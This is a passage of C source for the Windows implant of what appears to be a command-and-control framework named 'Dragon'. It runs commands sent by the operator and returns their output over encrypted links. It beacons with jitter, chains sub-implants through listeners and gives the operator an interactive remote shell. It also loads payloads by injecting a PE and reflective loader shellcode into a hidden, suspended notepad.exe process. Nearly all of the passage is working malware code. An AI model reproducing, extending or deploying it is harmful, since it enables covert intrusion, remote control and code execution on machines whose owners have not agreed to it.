    char *cmdLine = malloc(needed);
    if (!cmdLine) return;
    snprintf(cmdLine, needed, "cmd.exe /c %s", cmd);
    if (!CreateProcess(NULL, cmdLine, NULL, NULL, TRUE, 0, NULL, NULL, &si, &pi)) {
        CloseHandle(hRead); CloseHandle(hWrite);
        return;
    }
    free(cmdLine);
    CloseHandle(hWrite);

    const size_t TAG      = crypto_aead_chacha20poly1305_ietf_ABYTES;
    const size_t MAX_CLEAR = sizeof(((PACKET_DRAGON*)0)->payload) - TAG - CTR_HDR;
    DWORD bytesRead;
    char  buffer[2040];

    while (ReadFile(hRead, buffer, sizeof(buffer), &bytesRead, NULL)
           && bytesRead > 0) {
        size_t sent = 0;
        while (sent < bytesRead) {
            size_t chunk = (bytesRead - sent > MAX_CLEAR)
                         ? MAX_CLEAR : (bytesRead - sent);
            if (two_layer_send(conn, trans, "0x02",
                               buffer + sent, (uint16_t)chunk) != 0) {
                printf("[ERROR] execute_command send failed\n");
                goto cleanup;
            }
            sent += chunk;
        }
    }
cleanup:
    CloseHandle(hRead);
    CloseHandle(pi.hProcess);
    CloseHandle(pi.hThread);
}

/* =========================================================================
 * Beacon thread
 * ====================================================================== */

typedef struct { transport_conn_t *conn; transport_t *trans; } BEACON_CTX;

/* =========================================================================
 * sendBeacons
 *
 * Background thread that sends periodic beacon packets (opcode 0x01)
 * to keep the connection alive. Used only on TCP transport where
 * there is no implicit polling. Runs forever.
 * ====================================================================== */

DWORD WINAPI sendBeacons(LPVOID data) {
    BEACON_CTX *ctx  = (BEACON_CTX*)data;
    transport_conn_t *conn  = ctx->conn;
    transport_t      *trans = ctx->trans;
    free(ctx);  /* no longer needed after extracting fields */
    while (g_conn_alive) {
        int base_ms = g_beacon_interval_s * 1000;
        int jitter_range = (base_ms * g_jitter_pct) / 100;
        int jitter = jitter_range > 0
            ? (int)(randombytes_uniform((uint32_t)(2 * jitter_range + 1))) - jitter_range
            : 0;
        Sleep(base_ms + jitter);
        if (!g_conn_alive) break;
        if (two_layer_send(conn, trans, "0x01", NULL, 0) != 0) {
            printf("[ERROR] beacon send failed\n");
            break;
        }
    }
    printf("[BEACON] thread exiting\n");
    return 0;
}

/* =========================================================================
 * find_listener_by_port
 *
 * Returns the ListenerNode for the given port, or NULL if no
 * listener exists on that port. Thread-safe.
 * ====================================================================== */

ListenerNode *find_listener_by_name(const char *name) {
    EnterCriticalSection(&listener_list_mutex);
    ListenerNode *curr = listener_list;
    while (curr) {
        if (strcmp(curr->name, name) == 0) {
            LeaveCriticalSection(&listener_list_mutex);
            return curr;
        }
        curr = curr->next;
    }
    LeaveCriticalSection(&listener_list_mutex);
    return NULL;
}

/* =========================================================================
 * consume_handshake_blob
 *
 * Decrypts and discards a handshake payload (0x11 or 0x12) that
 * the server sends as an encrypted blob. The decryption advances
 * the rx counter to keep it in sync. Returns 0 on success.
 * ====================================================================== */

static int consume_handshake_blob(const PACKET_DRAGON *pkt) {
    uint8_t dummy[sizeof(pkt->payload)];
    uint16_t dummy_len;
    if (dragon_decrypt_blob(key_rx, iv_rx,
                            (const uint8_t*)pkt->payload,
                            pkt->payload_size,
                            dummy, &dummy_len) != 0) {
        printf("[ERROR] Handshake blob decrypt failed (opcode %s)\n",
               pkt->opCode);
        return -1;
    }
    return 0;
}

/* =========================================================================
 * get_listeners_text
 *
 * Builds a human-readable string listing all active listeners with
 * transport type, port, and occupancy status.
 * Caller must free the returned buffer. Thread-safe.
 * ====================================================================== */

static char *get_listeners_text(void) {
    char *buf = malloc(LISTENER_TEXT_BUFSIZE);
    if (!buf) return NULL;
    size_t cap = LISTENER_TEXT_BUFSIZE, used = 0;
    EnterCriticalSection(&listener_list_mutex);
    ListenerNode *n = listener_list;
    if (!n) {
        int w = snprintf(buf, cap, "(no listener active)\n");
        if (w > 0 && (size_t)w < cap) used = w;
    }
    while (n) {
        int w = snprintf(buf + used, cap - used,
                         "Name: %s - Type: %s - Port: %d (occupied? %s)\n",
                         n->name, n->trans->name, n->port,
                         n->client_conn ? "YES" : "NO");
        if (w < 0) break;
        if ((size_t)w >= cap - used) { used = cap - 1; break; }
        used += w;
        n = n->next;
    }
    LeaveCriticalSection(&listener_list_mutex);
    buf[used] = '\0';
    return buf;
}

/* =========================================================================
 * fragment_and_send
 *
 * Splits a text buffer into chunks that fit in a single packet
 * payload and sends each chunk via two_layer_send. Sends a final
 * empty packet as an end-of-data marker.
 * ====================================================================== */

static void fragment_and_send(transport_conn_t *conn, transport_t *trans,
                               const char *op, const char *text)
{
    const size_t TAG      = crypto_aead_chacha20poly1305_ietf_ABYTES;
    const size_t MAX_CLEAR = sizeof(((PACKET_DRAGON*)0)->payload) - TAG - CTR_HDR;
    size_t len  = strnlen(text, ROUTES_TEXT_BUFSIZE);
    size_t sent = 0;
    while (sent < len) {
        size_t chunk = (len - sent > MAX_CLEAR) ? MAX_CLEAR : (len - sent);
        if (two_layer_send(conn, trans, op, text + sent, (uint16_t)chunk) != 0) {
            printf("[ERROR] fragment_and_send: send failed\n");
            return;
        }
        sent += chunk;
    }
    two_layer_send(conn, trans, op, NULL, 0);
}

/* =========================================================================
 * packet_is_for_me
 *
 * Returns non-zero if the packet's target_id matches this client's
 * current_id.
 * ====================================================================== */

static int packet_is_for_me(const PACKET_DRAGON *p) {
    return strncmp(p->target_id, current_id, ID_LEN) == 0;
}

/* =========================================================================
 * listener_thread
 *
 * Runs a listener that accepts one sub-client at a time. Performs
 * the father-side ECDH handshake, creates a PendingRoute, forwards
 * the sub-client's init and handshake packets upstream, and then
 * enters an infinite relay loop (child -> upstream). The reverse
 * direction (upstream -> child) is handled by receiveFromServer
 * via the routing table. Cleans up and restarts on disconnect.
 * ====================================================================== */

DWORD WINAPI listener_thread(LPVOID arg) {
    ListenerNode* node = (ListenerNode*)arg;
 
    while (1) {
        printf("[LISTENER] waiting for connection in port %d\n", node->port);
        fflush(stdout);
        if (node->client_conn != NULL) { Sleep(100); continue; }
 
        transport_conn_t *conn = node->trans->accept(node->listen_fd, NULL);
        printf("[LISTENER] accept() riturned: %p\n", (void*)conn);
        fflush(stdout);
        if (!conn) continue;
        node->client_conn = conn;
 
        printf("[LISTENER] call dragon handshake\n");
        fflush(stdout);
 
        uint8_t priv_father[32], pub_father[32];
        crypto_box_keypair(pub_father, priv_father);
        uint8_t cli_pub[32];
 
        if (strcmp(node->trans->name, "https") == 0 ||
            strcmp(node->trans->name, "http")  == 0)
        {
            if (!recv_all(conn, node->trans, cli_pub, 32)) {
                printf("[LISTENER] recv pub_client FAILED\n");
                node->trans->close(conn); node->client_conn = NULL; continue;
            }
            if (!send_all(conn, node->trans, pub_father, 32)) {
                printf("[LISTENER] send pub_father FAILED\n");
                node->trans->close(conn); node->client_conn = NULL; continue;
            }
        }
        else
        {
            if (!send_all(conn, node->trans, pub_father, 32)) {
                printf("[LISTENER] send pub_father FAILED\n");
                node->trans->close(conn); node->client_conn = NULL; continue;
            }
            if (!recv_all(conn, node->trans, cli_pub, 32)) {
                printf("[LISTENER] recv pub_client FAILED\n");
                node->trans->close(conn); node->client_conn = NULL; continue;
            }
        }
 
        printf("[LISTENER] handshake completed, deriving keys\n");
        fflush(stdout);
 
        uint8_t shared[32];
        if (crypto_scalarmult(shared, priv_father, cli_pub) != 0) {
            node->trans->close(conn); node->client_conn = NULL; continue;
        }
        uint8_t km[64];
        crypto_kdf_derive_from_key(km, 64, 0x01, "DRAGONHS", shared);
        uint8_t key_enc_sub[KEY_LEN], base_iv_sub[NONCE_LEN];
        crypto_generichash(key_enc_sub, KEY_LEN,   km, 64, (uint8_t*)"enc", 3);
        crypto_generichash(base_iv_sub, NONCE_LEN, km, 64, (uint8_t*)"iv",  2);
        sodium_memzero(shared, sizeof shared);
        sodium_memzero(km,     sizeof km);
 
        PendingRoute *pending = malloc(sizeof(PendingRoute));
        if (!pending) {
            node->trans->close(conn); node->client_conn = NULL; continue;
        }
        pending->conn  = conn;
        pending->trans = node->trans;
        memcpy(pending->key_enc, key_enc_sub, KEY_LEN);
        memcpy(pending->base_iv, base_iv_sub, NONCE_LEN);
        pending->tx_ctr = malloc(sizeof(dr_ctr_t));
        pending->rx_ctr = malloc(sizeof(dr_ctr_t));
        if (!pending->tx_ctr || !pending->rx_ctr) {
            free(pending->tx_ctr); free(pending->rx_ctr); free(pending);
            node->trans->close(conn); node->client_conn = NULL; continue;
        }
        atomic_init(pending->tx_ctr, 0);
        atomic_init(pending->rx_ctr, 0);
        InitializeCriticalSection(&pending->mu);
        InitializeConditionVariable(&pending->route_ready);
        pending->route_assigned = FALSE;
        pending->assigned_id[0] = '\0';

        pending->child_profile_received = 0;
        PACKET_DRAGON prof_pkt = {0};
        if (receive_packet_simple(conn, node->trans, &prof_pkt, key_enc_sub, base_iv_sub) == 0 && strncmp(prof_pkt.opCode, OPCODE_PROFILE, 6) == 0)
        {
            if (profile_deserialize((uint8_t *)prof_pkt.payload,
                                    prof_pkt.payload_size,
                                    &pending->child_profile) == 0) {
                pending->child_profile_received = 1;
                printf("[LISTENER] Received profile from child\n");
                profile_dump(&pending->child_profile);
            } else {
                printf("[LISTENER] Failed to deserialize child profile\n");
            }
        } else {
            printf("[LISTENER] Expected 0x50 profile from child\n");
        }
 
        EnterCriticalSection(&pending_list_mutex);
        pending->next = pending_list;
        pending_list  = pending;
        LeaveCriticalSection(&pending_list_mutex);
 
        /* -- Send 0x00 with ID to child -- */
        PACKET_DRAGON packet = {0};
        snprintf(packet.opCode,   OPCODE_LEN, "%s", "0x00");
        snprintf(packet.payload,  ID_LEN,     "%s", current_id);
        packet.payload_size = (uint16_t)strlen(packet.payload);
        packet.target_level = 1;
 
        if (send_packet_simple(conn, node->trans, &packet,
                        key_enc_sub, base_iv_sub, pending->tx_ctr) < 0) {
            abort_pending(pending, node, conn); continue;
        }
        printf("[LISTENER] 0x00 with ID father sent\n");
 
        /* -- Riceive 0x00 from child (MAC|father_id|port) -- */
        memset(&packet, 0, sizeof(packet));
        if (receive_packet_simple(conn, node->trans, &packet,
                           key_enc_sub, base_iv_sub) != 0
            || strncmp(packet.opCode, "0x00", OPCODE_LEN) != 0) {
            abort_pending(pending, node, conn); continue;
        }
        printf("[LISTENER] 0x00 received from child, forwarding\n");
 
        /* -- Forwarding 0x00 upstream -- */
        if (LEVEL_CLIENT > 1) {
            if (send_packet_simple(upstream_conn, upstream_trans, &packet,
                            key_enc_father, base_iv_father,
                            &tx_ctr_father) < 0) {
                abort_pending(pending, node, conn); continue;
            }
        } else {
            if (send_packet(upstream_conn, upstream_trans, &packet,
                            key_tx, iv_tx, &tx_ctr, ck_tx, &tx_epoch) < 0) {
                abort_pending(pending, node, conn); continue;
            }
        }
 
        /* -- Wating receiveFromServer handle 0x0D and assign the ID --
         * No busy-wait: condition variable with timeout of 30 seconds. */
        char assigned_id[ID_LEN] = {0};
        BOOL timed_out = FALSE;
        EnterCriticalSection(&pending->mu);
        while (!pending->route_assigned) {
            if (!SleepConditionVariableCS(&pending->route_ready,
                                          &pending->mu, 30000)) {
                timed_out = TRUE;
                break;
            }
        }
        if (!timed_out)
            snprintf(assigned_id, ID_LEN, "%s", pending->assigned_id);
        LeaveCriticalSection(&pending->mu);
 
        if (timed_out) {
            /* pending could be already been removed from the list from
             * receiveFromServer in good race: abort_pending
             * handle both cases. */
            abort_pending(pending, node, conn);
            continue;
        }
 
        /* From here pending is already out of the pending list (removed from receiveFromServer).
         * No call remove_pending(pending). */
 
        /* -- Receive 0x10 from child (ephimeral pubkey for ECDH with server) -- */
        memset(&packet, 0, sizeof(packet));
        if (receive_packet_simple(conn, node->trans, &packet,
                           key_enc_sub, base_iv_sub) != 0
            || strncmp(packet.opCode, "0x10", OPCODE_LEN) != 0) {
            printf("[LISTENER] 0x10 waited but not received\n");
            node->trans->close(conn);
            node->client_conn = NULL;
            DeleteCriticalSection(&pending->mu);
            free(pending->tx_ctr); free(pending->rx_ctr); free(pending);
            continue;
        }
        printf("[LISTENER] OK 0x10 received from child\n");
 
        /* Set the correct target_id before send */
        snprintf(packet.target_id, ID_LEN, "%s", assigned_id);
 
        /* -- Forward 0x10 upstream -- */
        if (LEVEL_CLIENT > 1) {
            if (send_packet_simple(upstream_conn, upstream_trans, &packet,
                            key_enc_father, base_iv_father,
                            &tx_ctr_father) < 0) {
                printf("[LISTENER] forwarding 0x10 upstream FAILED\n");
                node->trans->close(conn);
                node->client_conn = NULL;
                DeleteCriticalSection(&pending->mu);
                free(pending->tx_ctr); free(pending->rx_ctr); free(pending);
                continue;
            }
        } else {
            if (send_packet(upstream_conn, upstream_trans, &packet,
                            key_tx, iv_tx, &tx_ctr, ck_tx, &tx_epoch) < 0) {
                printf("[LISTENER] forwarding 0x10 upstream FAILED\n");
                node->trans->close(conn);
                node->client_conn = NULL;
                DeleteCriticalSection(&pending->mu);
                free(pending->tx_ctr); free(pending->rx_ctr); free(pending);
                continue;
            }
        }
        printf("[LISTENER] OK forwarding 0x10 upstream\n");
 
        /* -- Receive 0x13 from child (confirming handshake with server) -- */
        memset(&packet, 0, sizeof(packet));
        if (receive_packet_simple(conn, node->trans, &packet,
                           key_enc_sub, base_iv_sub) != 0
            || strncmp(packet.opCode, "0x13", OPCODE_LEN) != 0) {
            printf("[LISTENER] 0x13 not received\n");
            node->trans->close(conn);
            node->client_conn = NULL;
            DeleteCriticalSection(&pending->mu);
            free(pending->tx_ctr); free(pending->rx_ctr); free(pending);
            continue;
        }
        printf("[LISTENER] OK 0x13 received from child\n");
 
        /* Set correct target_id before forwarding 0x13.
         * The server uses pack.target_id to identify sub-client
         * and send 0x12. Without this the server is not able to find the
         * sub-client and 0x12 is not ever sent. */
        snprintf(packet.target_id, ID_LEN, "%s", assigned_id);
 
        /* -- Forward 0x13 upstream -- */
        if (LEVEL_CLIENT > 1) {
            if (send_packet_simple(upstream_conn, upstream_trans, &packet,
                            key_enc_father, base_iv_father,
                            &tx_ctr_father) < 0) {
                printf("[LISTENER] forward 0x13 upstream FAILED\n");
                node->trans->close(conn);
                node->client_conn = NULL;
                DeleteCriticalSection(&pending->mu);
                free(pending->tx_ctr); free(pending->rx_ctr); free(pending);
                continue;
            }
        } else {
            if (send_packet(upstream_conn, upstream_trans, &packet,
                            key_tx, iv_tx, &tx_ctr, ck_tx, &tx_epoch) < 0) {
                printf("[LISTENER] forward 0x13 upstream FAILED\n");
                node->trans->close(conn);
                node->client_conn = NULL;
                DeleteCriticalSection(&pending->mu);
                free(pending->tx_ctr); free(pending->rx_ctr); free(pending);
                continue;
            }
        }
        printf("[LISTENER] OK forward 0x13 upstream - handshake complited\n");
 
        /* -- Loop of relay: child -> upstream --
         * receiveFromServer handles the opposit direction (upstream -> child)
         * through the routing table. */
        uint8_t  key_enc_down[KEY_LEN];
        uint8_t  base_iv_down[NONCE_LEN];
        memcpy(key_enc_down, key_enc_sub,  KEY_LEN);
        memcpy(base_iv_down, base_iv_sub,  NONCE_LEN);
 
        PACKET_DRAGON pkt;
        for (;;) {
            if (receive_packet_simple(conn, node->trans, &pkt,
                               key_enc_down, base_iv_down) != 0) {
                printf("[RELAY] receive from child failed - disconnection\n");
                break;
            }
            if (LEVEL_CLIENT > 1) {
                if (send_packet_simple(upstream_conn, upstream_trans, &pkt,
                                key_enc_father, base_iv_father,
                                &tx_ctr_father) != 0) {
                    printf("[RELAY] send to father failed\n"); break;
                }
            } else {
                if (send_packet(upstream_conn, upstream_trans, &pkt,
                                key_tx, iv_tx, &tx_ctr, ck_tx, &tx_epoch) != 0) {
                    printf("[RELAY] send to father failed\n"); break;
                }
            }
        }
 
        /* -- Cleanup after the disconnection of the child -- */

        /* Remove the route entry BEFORE closing the connection so that
         * receiveFromServer cannot forward through a freed conn / counters.
         * The route's tx_ctr and rx_ctr are the same pointers as
         * pending->tx_ctr / rx_ctr, so we do NOT free them here — the
         * pending cleanup below takes care of that. */
        EnterCriticalSection(&routing_table_mutex);
        {
            RouteTable **pp = &routing_table;
            while (*pp) {
                if ((*pp)->conn == conn) {
                    RouteTable *dead = *pp;
                    *pp = dead->next;
                    /* do NOT free dead->tx_ctr / rx_ctr — owned by pending */
                    free(dead);
                    printf("[LISTENER] route entry removed for child\n");
                    break;
                }
                pp = &(*pp)->next;
            }
        }
        LeaveCriticalSection(&routing_table_mutex);

        node->trans->close(conn);
        node->client_conn = NULL;
        DeleteCriticalSection(&pending->mu);
        free(pending->tx_ctr);
        free(pending->rx_ctr);
        free(pending);
        printf("[LISTENER] child disconnected, coming back to the listener\n");
    }
    return 0;
}

/* =========================================================================
 * add_listener
 *
 * Creates a new listener on the given port using the specified
 * transport. Allocates a ListenerNode, binds the socket, and
 * spawns listener_thread to handle incoming connections.
 * ====================================================================== */

int add_listener(const char *transport_name, int port, const malleable_profile_t *prof, const char *name) {
    transport_t *trans = transport_get(transport_name);
    if (!trans) { printf("[!] transport %s not found\n", transport_name); return -1; }
    if (prof && strcmp(transport_name, "smb") == 0)
        smb_apply_pipe_name(prof->smb_pipe_name);

    int listen_fd = trans->listen(port);
    if (listen_fd < 0) { printf("[!] listen failed (port %d)\n", port); return -1; }

    if (prof) {
        if (strcmp(transport_name, "http") == 0)
            http_server_set_listener_profile(listen_fd, prof);
        else if (strcmp(transport_name, "https") == 0)
            https_server_set_listener_profile(listen_fd, prof);
    }
    ListenerNode* node = malloc(sizeof(ListenerNode));
    memset(node, 0, sizeof(ListenerNode));
    strncpy(node->name, name, sizeof(node->name) - 1);
    node->trans = trans;
    node->listen_fd = listen_fd;
    node->port = port;
    node->client_conn = NULL;
    node->client_thread = NULL;
    if (prof) {
        memcpy(&node->profile, prof, sizeof(node->profile));
        node->profile_loaded = 1;
    } else {
        memset(&node->profile, 0, sizeof(node->profile));
        node->profile_loaded = 0;
    }
    node->thread = CreateThread(NULL, 0, listener_thread, (LPVOID)node, 0, NULL);
    EnterCriticalSection(&listener_list_mutex);
    node->next = listener_list;
    listener_list = node;
    LeaveCriticalSection(&listener_list_mutex);
    printf("[+] Listener '%s' active port %d (profile: %s)\n", name, port, node->profile_loaded ? "yes" : "no");
    return 0;
}

/* =========================================================================
 * remove_listener
 *
 * Stops and removes the listener on the given port. Closes any
 * active child connection, terminates the listener thread, and
 * frees the ListenerNode. Thread-safe.
 * ====================================================================== */

void remove_listener(const char *name) {
    EnterCriticalSection(&listener_list_mutex);
    ListenerNode **curr = &listener_list;
    while (*curr) {
        if (strcmp((*curr)->name, name) == 0) {
            ListenerNode* to_del = *curr;
            *curr = to_del->next;
            if (to_del->client_conn) {
                to_del->trans->close(to_del->client_conn);
                to_del->client_conn = NULL;
            }
            if (to_del->thread) {
                TerminateThread(to_del->thread, 0);
                CloseHandle(to_del->thread);
            }
            free(to_del);
            printf("[-] Listener '%s' closed\n", name);
            break;
        }
        curr = &((*curr)->next);
    }
    LeaveCriticalSection(&listener_list_mutex);
}

/* =========================================================================
 * Exec in memory function
 * ====================================================================== */

typedef struct {
    HANDLE            hRead;
    transport_conn_t *conn;
    transport_t      *trans;
} PipeReaderCtx;

/* =========================================================================
 * pipe_reader
 *
 * Background thread that drains a pipe handle and sends each read
 * chunk to the server as command output (opcode 0x02). Used by
 * exec_native_in_sacrificial to capture the PE's stdout.
 * ====================================================================== */

static DWORD WINAPI pipe_reader(LPVOID arg)
{
    PipeReaderCtx *r = (PipeReaderCtx*)arg;
    char  buf[4096];
    DWORD nRead;
    while (ReadFile(r->hRead, buf, sizeof buf, &nRead, NULL) && nRead > 0)
        two_layer_send(r->conn, r->trans, "0x02", buf, (uint16_t)nRead);
    return 0;
}

/* =========================================================================
 * exec_native_in_sacrificial
 *
 * Executes a native PE in a sacrificial notepad.exe process.
 * Creates the process suspended, writes the PE and the reflective
 * loader shellcode into its memory, starts a pipe reader thread to
 * capture stdout, and launches the loader via CreateRemoteThread.
 * Terminates the sacrificial process when done.
 * ====================================================================== */

static void exec_native_in_sacrificial(ExecMemCtx *ctx)
{
    HANDLE hRead = NULL, hWrite = NULL;
    SECURITY_ATTRIBUTES sa = {sizeof sa, NULL, TRUE};
    if (!CreatePipe(&hRead, &hWrite, &sa, 0)) {
        printf("[EXEC] CreatePipe failed: %lu\n", GetLastError());
        two_layer_send(ctx->conn, ctx->trans, "0x02", NULL, 0);
        return;
    }
    SetHandleInformation(hRead, HANDLE_FLAG_INHERIT, 0);

    STARTUPINFOA si = {0};
    si.cb          = sizeof si;
    si.dwFlags     = STARTF_USESTDHANDLES | STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_HIDE;
    si.hStdOutput  = hWrite;
    si.hStdError   = hWrite;
    si.hStdInput   = GetStdHandle(STD_INPUT_HANDLE);

    char sacrificial[MAX_PATH];
    GetSystemDirectoryA(sacrificial, MAX_PATH);
    strcat_s(sacrificial, MAX_PATH, "\\notepad.exe");

    char cmdLine[4096];
    if (ctx->args[0])
        snprintf(cmdLine, sizeof cmdLine, "notepad.exe %s", ctx->args);
    else
        strncpy(cmdLine, "notepad.exe", sizeof cmdLine - 1);

    PROCESS_INFORMATION pi = {0};
    if (!CreateProcessA(sacrificial, cmdLine, NULL, NULL, TRUE,
                        CREATE_SUSPENDED | CREATE_NO_WINDOW,
                        NULL, NULL, &si, &pi)) {
        printf("[EXEC] CreateProcess failed: %lu\n", GetLastError());
        CloseHandle(hRead); CloseHandle(hWrite);
        two_layer_send(ctx->conn, ctx->trans, "0x02", NULL, 0);
        return;
    }
    CloseHandle(hWrite); hWrite = NULL;

    /* -- Write PE raw into the child process -- */
    LPVOID remote_pe = VirtualAllocEx(pi.hProcess, NULL,
                                       (SIZE_T)ctx->pe_size,
                                       MEM_RESERVE | MEM_COMMIT,
                                       PAGE_READWRITE);
    if (!remote_pe) { printf("[EXEC] VirtualAllocEx PE failed\n"); goto cleanup; }

    SIZE_T written = 0;
    if (!WriteProcessMemory(pi.hProcess, remote_pe,
                             ctx->pe_bytes, (SIZE_T)ctx->pe_size, &written)) {
        printf("[EXEC] WriteProcessMemory PE failed\n"); goto cleanup;
    }

    /* -- LoaderParam -- */
    LoaderParam lp = {0};
    lp.pe_base   = (uint8_t*)remote_pe;
    lp.fnLoadLib = (fn_LoadLibraryA_t)
                   GetProcAddress(GetModuleHandleA("kernel32.dll"), "LoadLibraryA");
    lp.fnGetProc = (fn_GetProcAddress_t)
                   GetProcAddress(GetModuleHandleA("kernel32.dll"), "GetProcAddress");
    lp.fnVAlloc  = (fn_VirtualAlloc_t)
                   GetProcAddress(GetModuleHandleA("kernel32.dll"), "VirtualAlloc");
    lp.fnFlush   = (fn_RtlFlushCache_t)
                   GetProcAddress(GetModuleHandleA("kernel32.dll"), "RtlFlushInstructionCache");

    SIZE_T loader_size  = reflective_loader_bin_len;
    LPVOID remote_param = VirtualAllocEx(pi.hProcess, NULL,
                                          sizeof(LoaderParam) + loader_size,
                                          MEM_RESERVE | MEM_COMMIT,
                                          PAGE_EXECUTE_READWRITE);
    if (!remote_param) { printf("[EXEC] VirtualAllocEx loader failed\n"); goto cleanup; }

        BOOL r1 = WriteProcessMemory(pi.hProcess, remote_param,
                                  &lp, sizeof lp, &written);
    printf("[EXEC] WPM LoaderParam: %s (%zu byte)\n",
           r1 ? "OK" : "FAIL", (size_t)written);

    uint8_t *remote_code = (uint8_t*)remote_param + sizeof(LoaderParam);
    BOOL r2 = WriteProcessMemory(pi.hProcess, remote_code,
                                  reflective_loader_bin, loader_size, &written);
    printf("[EXEC] WPM shellcode: %s (%zu byte)\n",
           r2 ? "OK" : "FAIL", (size_t)written);
    if (!r2) goto cleanup;

    PipeReaderCtx rctx = { hRead, ctx->conn, ctx->trans };
    HANDLE hReader = CreateThread(NULL, 0, pipe_reader, &rctx, 0, NULL);
    if (!hReader) {
        printf("[EXEC] CreateThread reader failed: %lu\n", GetLastError());
        goto cleanup;
    }

    HANDLE hRemote = CreateRemoteThread(
        pi.hProcess, NULL, 0,
        (LPTHREAD_START_ROUTINE)remote_code,
        remote_param, 0, NULL);
    if (!hRemote) {
        printf("[EXEC] CreateRemoteThread failed: %lu\n", GetLastError());
        TerminateProcess(pi.hProcess, 0);
        WaitForSingleObject(hReader, INFINITE);
        CloseHandle(hReader);
        goto cleanup;
    }

    printf("[EXEC] loader thread run, waiting...\n");

    WaitForSingleObject(hRemote, 60000);
    DWORD remoteExitCode = 0;
    GetExitCodeThread(hRemote, &remoteExitCode);
    printf("[EXEC] loader exit code: 0x%08lX\n", remoteExitCode);
    CloseHandle(hRemote);

    printf("[EXEC] loader completed\n");

    TerminateProcess(pi.hProcess, 0);

    printf("[EXEC] process terminated\n");

    WaitForSingleObject(hReader, INFINITE);

    printf("[EXEC] reader completed\n");
    CloseHandle(hReader);

    printf("[EXEC] Execution completed\n");

cleanup:
    WaitForSingleObject(pi.hProcess, 1000);
    TerminateProcess(pi.hProcess, 0); 
    CloseHandle(pi.hProcess);
    CloseHandle(pi.hThread);
    if (hRead)  CloseHandle(hRead);
    if (hWrite) CloseHandle(hWrite);
    two_layer_send(ctx->conn, ctx->trans, "0x02", NULL, 0);
    printf("[EXEC-NATIVE] terminator sent\n");
}

/* =========================================================================
 * exec_mem_thread
 *
 * Entry point for in-memory execution. Checks whether the PE is a
 * .NET assembly or a native binary and dispatches accordingly.
 * .NET path is not yet implemented. Frees the PE buffer and context
 * on exit.
 * ====================================================================== */

DWORD WINAPI exec_mem_thread(LPVOID arg)
{
    ExecMemCtx *ctx = (ExecMemCtx*)arg;
 
    if (is_coff_bof(ctx->pe_bytes, ctx->pe_size)) {
        printf("[EXEC] BOF file\n");
        exec_bof_in_process(ctx);
    } else if (pe_is_dotnet(ctx->pe_bytes)) {
        printf("[EXEC] Assembly .NET - CLR hosting in-process\n");
        exec_dotnet_in_process(ctx);
    } else {
        printf("[EXEC] PE native - reflective loading\n");
        exec_native_in_sacrificial(ctx);
    }
 
    free(ctx->pe_bytes);
    free(ctx);
    return 0;
}

/* =========================================================================
 * receiveFromServer  -  thread principale di ricezione
 * ====================================================================== */

/* =========================================================================
 * receiveFromServer
 *
 * Main receive loop running in a dedicated thread. Decrypts incoming
 * packets and dispatches based on opcode:
 *   - Packets for this client: command exec, shell I/O, file
 *     upload/download, exec-in-memory, listener/route management.
 *   - Packets for other clients: forwarded via the routing table.
 * Handles both single-layer (level 1) and double-layer (level > 1)
 * decryption. Runs until the connection drops.
 * ====================================================================== */

typedef struct { transport_conn_t *conn; transport_t *trans; } ThreadConn;

DWORD WINAPI receiveFromServer(LPVOID data) {
    ThreadConn *ctx               = (ThreadConn*)data;
    transport_conn_t *server_conn  = ctx->conn;
    transport_t      *server_trans = ctx->trans;
    PACKET_DRAGON received_packet;
 
    while (1) {
        int recv_result;
        if (LEVEL_CLIENT > 1)
            recv_result = receive_packet_simple(server_conn, server_trans,
                                                &received_packet,
                                                key_enc_father, base_iv_father);
        else
            recv_result = receive_packet(server_conn, server_trans,
                                        &received_packet,
                                        key_rx, iv_rx, ck_rx,
                                        &rx_epoch, &last_rx_ctr);
 
        if (recv_result != 0) {
            printf("[ERROR] recv failed — connection lost\n");
            break;  /* exit recv loop so reconnection can proceed */
        }
 
        printf("[DEBUG] Rx opCode=%s size=%d level=%d\n",
               received_packet.opCode,
               received_packet.payload_size,
               received_packet.target_level);
 
        if (received_packet.target_level == LEVEL_CLIENT
            && packet_is_for_me(&received_packet))
        {
            uint8_t decrypted_payload[sizeof(received_packet.payload)];
            const uint8_t *payload_ptr =
                (const uint8_t *)received_packet.payload;
 
            if (LEVEL_CLIENT > 1) {
                uint16_t clear_len;
                if (dragon_decrypt_blob(key_rx, iv_rx,
                                        payload_ptr,
                                        received_packet.payload_size,
                                        decrypted_payload, &clear_len) != 0) {
                    printf("[ERROR] Failed to decrypt payload\n");
                    continue;
                }
                payload_ptr = decrypted_payload;
                received_packet.payload_size = clear_len;
            }
 
            /* -- EXEC_CMD -- */
            if (strncmp(received_packet.opCode, "0x02", OPCODE_LEN) == 0) {
                char cmd_buf[2041];
                size_t plen = received_packet.payload_size;
                if (plen > sizeof cmd_buf - 1) plen = sizeof cmd_buf - 1;
                if (!payload_ptr) return -1;
                memcpy(cmd_buf, payload_ptr, plen);
                cmd_buf[plen] = '\0';
                execute_command(cmd_buf, server_conn, server_trans);
                two_layer_send(server_conn, server_trans, "0x02", NULL, 0);
            }
 
            /* -- SHELL_START -- */
            else if (strncmp(received_packet.opCode, "0x03", OPCODE_LEN) == 0) {
                if (!g_shell || !g_shell->active)
                    start_interactive_shell(server_conn, server_trans);
                if (IS_HTTP)  http_set_shell_active(server_conn, 1);
                if (IS_HTTPS) https_set_shell_active(server_conn, 1);
            }
 
            /* -- SHELL_DATA -- */
            else if (!strncmp(received_packet.opCode, "0x05", OPCODE_LEN)
                     && g_shell && g_shell->active)
            {
                DWORD wr;
                WriteFile(g_shell->hStdiWrite,
                          payload_ptr, received_packet.payload_size,
                          &wr, NULL);
                char marker[] = "echo __SHELL_END__\r\n";
                WriteFile(g_shell->hStdiWrite, marker,
                          (DWORD)(sizeof marker - 1), &wr, NULL);
            }
 
            /* -- SHELL_END -- */
            else if (strncmp(received_packet.opCode, "0x06", OPCODE_LEN) == 0
                     && g_shell && g_shell->active)
            {
                if (g_shell->hStdiWrite) {
                    DWORD written;
                    const char exit_cmd[] = "exit\r\n";
                    WriteFile(g_shell->hStdiWrite, exit_cmd,
                              (DWORD)(sizeof exit_cmd - 1), &written, NULL);
                    CloseHandle(g_shell->hStdiWrite);
                    g_shell->hStdiWrite = NULL;
                }
                if (g_shell->hStdoutRead) {
                    CloseHandle(g_shell->hStdoutRead);
                    g_shell->hStdoutRead = NULL;
                }
                if (g_shell->hProcess) {
                    if (WaitForSingleObject(g_shell->hProcess, 200) == WAIT_TIMEOUT)
                        TerminateProcess(g_shell->hProcess, 0);
